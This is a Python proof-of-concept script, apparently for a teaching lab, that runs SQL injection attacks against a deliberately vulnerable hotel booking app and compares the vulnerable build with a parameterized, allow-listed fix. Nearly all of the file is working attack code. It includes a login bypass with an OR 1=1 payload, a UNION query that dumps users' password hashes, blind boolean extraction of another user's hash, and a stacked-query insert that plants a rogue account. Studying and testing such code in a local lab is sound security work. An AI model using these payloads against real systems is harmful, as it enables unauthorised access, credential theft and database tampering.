#!/usr/bin/env python3
"""
PoC / demo for the SQL injection vulnerabilities in the StayUnsafe booking app.

Target        : https://github.com/wyroxx/booking-vuln
Weakness      : CWE-89 (SQL Injection) - classic (in-band) and blind (boolean-based)
Vulnerable on : branch `vulnerable` (f-string SQL in app.py)
Fixed on      : branch `main` (parameterized queries + input allow-list)

The SAME script is pointed at either build:
    vulnerable instance -> every test reports [EXPLOITED]
    main (defended)     -> every test reports [BLOCKED]

It mirrors the buffer-overflow lab, where one payload is run against the
vulnerable, hardened and safe builds.

Setup expected (see README of the repo):
    docker compose up --build --wait -d
    docker compose exec web flask --app app create-user anna   # password: hotel-demo
    docker compose exec web flask --app app create-user boris  # password: hotel-demo

Usage:
    python3 sqli_poc.py                        # default http://127.0.0.1:8080
    BASE_URL=http://127.0.0.1:8081 python3 sqli_poc.py
    python3 sqli_poc.py --base-url http://127.0.0.1:8080

For the local, educational lab only. Never run against systems you do not own.
"""
import argparse
import http.cookiejar
import json
import os
import sys
import urllib.error
import urllib.request

KNOWN_USER = "anna"          # seeded account
KNOWN_VICTIM = "boris"       # second account whose hash we try to steal
WRONG_PW = "definitely-not-the-password"


def make_opener():
    cj = http.cookiejar.CookieJar()
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj)), cj


def post(opener, url, obj):
    data = json.dumps(obj).encode()
    req = urllib.request.Request(url, data=data,
                                 headers={"Content-Type": "application/json"})
    try:
        with opener.open(req, timeout=15) as r:
            return r.status, json.loads(r.read() or b"{}")
    except urllib.error.HTTPError as e:
        try:
            body = json.loads(e.read() or b"{}")
        except Exception:
            body = {}
        return e.code, body


def get_bookings(opener, base, hotel=None):
    url = base + "/api/bookings"
    if hotel is not None:
        url += "?hotel=" + urllib.parse.quote(hotel)
    try:
        with opener.open(url, timeout=15) as r:
            return r.status, json.loads(r.read() or b"{}")
    except urllib.error.HTTPError as e:
        try:
            body = json.loads(e.read() or b"{}")
        except Exception:
            body = {}
        return e.code, body


import urllib.parse  # noqa: E402  (after helpers for readability)


def banner(txt):
    print("\n" + "=" * 70)
    print(txt)
    print("=" * 70)


# --------------------------------------------------------------------------
# 1) Classic SQLi - authentication bypass (OR 1=1)
# --------------------------------------------------------------------------
def test_auth_bypass(base):
    banner("[1] CLASSIC SQLi - authentication bypass:  username = x' OR 1=1 --")
    opener, _ = make_opener()
    status, body = post(opener, base + "/api/login",
                         {"username": "x' OR 1=1 -- ", "password": WRONG_PW})
    print(f"    login status = {status}, body = {body}")
    if status == 200:
        # prove the session is valid by reading bookings
        s2, b2 = get_bookings(opener, base)
        print(f"    session check /api/bookings -> {s2}, "
              f"{len(b2.get('bookings', []))} row(s) visible")
        print("    [EXPLOITED] logged in without a valid password "
              f"(as '{body.get('username')}')")
        return "EXPLOITED"
    print("    [BLOCKED] injection treated as a literal username, login refused")
    return "BLOCKED"


# --------------------------------------------------------------------------
# 2) Classic SQLi - UNION dump of the Users table (cross-user data theft)
# --------------------------------------------------------------------------
def test_union_dump(base):
    banner("[2] CLASSIC SQLi - UNION dump of Users via booking search")
    # authenticate (bypass works on vuln; legit on main)
    opener, _ = make_opener()
    status, _ = post(opener, base + "/api/login",
                     {"username": "x' OR 1=1 -- ", "password": WRONG_PW})
    if status != 200:
        status, _ = post(opener, base + "/api/login",
                         {"username": KNOWN_USER, "password": "hotel-demo"})
    payload = ("' UNION SELECT id, username, password_hash, 'leak', 'leak' "
               "FROM Users -- ")
    s, body = get_bookings(opener, base, payload)
    rows = body.get("bookings", [])
    hashes = [(r.get("hotel"), r.get("hotel_name")) for r in rows
              if str(r.get("hotel_name", "")).startswith("scrypt:")]
    for user, h in hashes:
        print(f"    leaked -> user={user!r} hash={h[:40]}...")
    if hashes:
        print(f"    [EXPLOITED] {len(hashes)} password hash(es) exfiltrated "
              "through UNION")
        return "EXPLOITED"
    print("    [BLOCKED] payload matched literally, no Users data returned")
    return "BLOCKED"


# --------------------------------------------------------------------------
# 3) Blind SQLi - boolean-based extraction via the login oracle
# --------------------------------------------------------------------------
def test_blind(base, nchars=16):
    banner("[3] BLIND SQLi - boolean-based extraction via login oracle")

    reqs = [0]

    def oracle(cond):
        reqs[0] += 1
        opener, _ = make_opener()
        s, _ = post(opener, base + "/api/login",
                    {"username": f"zzz' OR ({cond}) -- ", "password": "x"})
        return s == 200

    t, f = oracle("1=1"), oracle("1=2")
    print(f"    oracle self-check: (1=1)->{t}  (1=2)->{f}")
    if not (t and not f):
        print("    [BLOCKED] no boolean oracle - login is parameterized")
        return "BLOCKED"

    sub = f"(SELECT password_hash FROM Users WHERE username='{KNOWN_VICTIM}')"
    out = ""
    for pos in range(1, nchars + 1):
        lo, hi = 32, 126
        while lo < hi:                       # binary search over the byte value
            mid = (lo + hi) // 2
            if oracle(f"unicode(substr({sub},{pos},1)) > {mid}"):
                lo = mid + 1
            else:
                hi = mid
        out += chr(lo)
    print(f"    blind-extracted {KNOWN_VICTIM}.password_hash[:{nchars}] = {out!r}")
    print(f"    ({reqs[0]} requests, no data ever returned in a response body)")
    print("    [EXPLOITED] data read one bit at a time with no direct output")
    return "EXPLOITED"


# --------------------------------------------------------------------------
# 4) Stacked-query injection via booking creation (executescript)
# --------------------------------------------------------------------------
def test_stacked(base):
    banner("[4] STACKED-QUERY SQLi - write via booking creation")
    opener, _ = make_opener()
    status, _ = post(opener, base + "/api/login",
                     {"username": "x' OR 1=1 -- ", "password": WRONG_PW})
    if status != 200:
        status, _ = post(opener, base + "/api/login",
                         {"username": KNOWN_USER, "password": "hotel-demo"})
    rogue = "mallory_poc"
    hotel = (f"x','2020-01-01','2020-01-02'); "
             f"INSERT INTO Users(username,password_hash) "
             f"VALUES('{rogue}','pwned'); -- ")
    s, body = post(opener, base + "/api/bookings",
                   {"hotel": hotel, "check_in": "2027-06-01",
                    "check_out": "2027-06-05"})
    print(f"    create-booking status = {s} (500 = side effect ran before error)")
    # verify by trying to confirm the rogue row through the UNION read
    payload = ("' UNION SELECT id, username, 'x','x','x' FROM Users "
               f"WHERE username='{rogue}' -- ")
    s2, b2 = get_bookings(opener, base, payload)
    created = any(r.get("hotel") == rogue for r in b2.get("bookings", []))
    if created:
        print(f"    rogue account '{rogue}' now exists in Users")
        print("    [EXPLOITED] second statement executed (arbitrary write)")
        return "EXPLOITED"
    print("    [BLOCKED] hotel rejected by allow-list / single-statement execute")
    return "BLOCKED"


def main():
    ap = argparse.ArgumentParser(description="SQLi PoC for the StayUnsafe app.")
    ap.add_argument("--base-url",
                    default=os.environ.get("BASE_URL", "http://127.0.0.1:8080"))
    ap.add_argument("--blind-chars", type=int, default=16)
    args = ap.parse_args()
    base = args.base_url.rstrip("/")

    print(f"[*] Target: {base}")
    try:
        with urllib.request.urlopen(base + "/api/hotels", timeout=10) as r:
            json.loads(r.read())
    except Exception as e:
        print(f"[!] Cannot reach {base}: {e}")
        return 2

    results = {
        "auth-bypass (classic)": test_auth_bypass(base),
        "union-dump (classic)": test_union_dump(base),
        "blind (boolean)": test_blind(base, args.blind_chars),
        "stacked-write": test_stacked(base),
    }

    banner("SUMMARY")
    for name, verdict in results.items():
        print(f"  [{verdict:9}] {name}")
    exploited = sum(v == "EXPLOITED" for v in results.values())
    print(f"\n  {exploited}/{len(results)} tests exploited this target.")
    if exploited == 0:
        print("  Target is defended (parameterized queries + input allow-list).")
    return 0


if __name__ == "__main__":
    sys.exit(main())
